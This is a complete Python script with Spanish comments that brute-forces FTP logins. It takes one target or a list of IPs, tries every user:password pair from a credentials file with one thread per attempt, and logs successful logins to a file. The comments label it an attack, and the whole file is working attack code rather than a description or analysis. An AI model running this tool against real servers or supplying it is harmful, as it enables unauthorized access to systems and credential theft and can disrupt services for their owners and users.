import ftplib
import threading
import argparse

# Argumentos de línea de comandos
parser = argparse.ArgumentParser(description="FTP Brute Force Script")
parser.add_argument("-t", "--target", help="IP o dominio objetivo")
parser.add_argument("-f", "--file", help="Archivo con múltiples IPs")
parser.add_argument("-p", "--port", type=int, default=21, help="Puerto FTP (por defecto 21)")
parser.add_argument("-c", "--credentials", default="users_pwds.txt", help="Archivo con credenciales (user:password)")
parser.add_argument("-th", "--threads", type=int, default=5, help="Número de hilos simultáneos")
args = parser.parse_args()

# Cargar las IPs
def load_targets():
    if args.target:
        return [args.target]
    elif args.file:
        with open(args.file, "r") as f:
            return [line.strip() for line in f.readlines() if line.strip()]
    else:
        print("[!] Debes especificar un objetivo con -t o un archivo con -f")
        exit()

# Cargar credenciales
def load_credentials():
    with open(args.credentials, "r") as f:
        return [line.strip().split(":") for line in f if ":" in line]

# Intentar acceso FTP
def attempt_ftp_login(ip, port, user, password):
    try:
        ftp = ftplib.FTP()
        ftp.connect(ip, port, timeout=5)
        ftp.login(user, password)
        print(f"[+] Acceso exitoso en {ip}:{port} con {user}:{password}")
        
        # Guardar credenciales válidas
        with open("success_log.txt", "a") as log:
            log.write(f"{ip}:{port} - {user}:{password}\n")
        
        ftp.quit()
    except ftplib.error_perm:
        print(f"[-] Falló en {ip}:{port} -> {user}:{password}")
    except Exception as e:
        print(f"[!] Error en {ip}:{port}: {str(e)}")

# Función para manejar intentos con múltiples threads
def brute_force_ftp(ip, port):
    credentials = load_credentials()
    for user, password in credentials:
        threading.Thread(target=attempt_ftp_login, args=(ip, port, user, password)).start()

# Iniciar ataque
def main():
    targets = load_targets()
    for ip in targets:
        brute_force_ftp(ip, args.port)

if __name__ == "__main__":
    main()
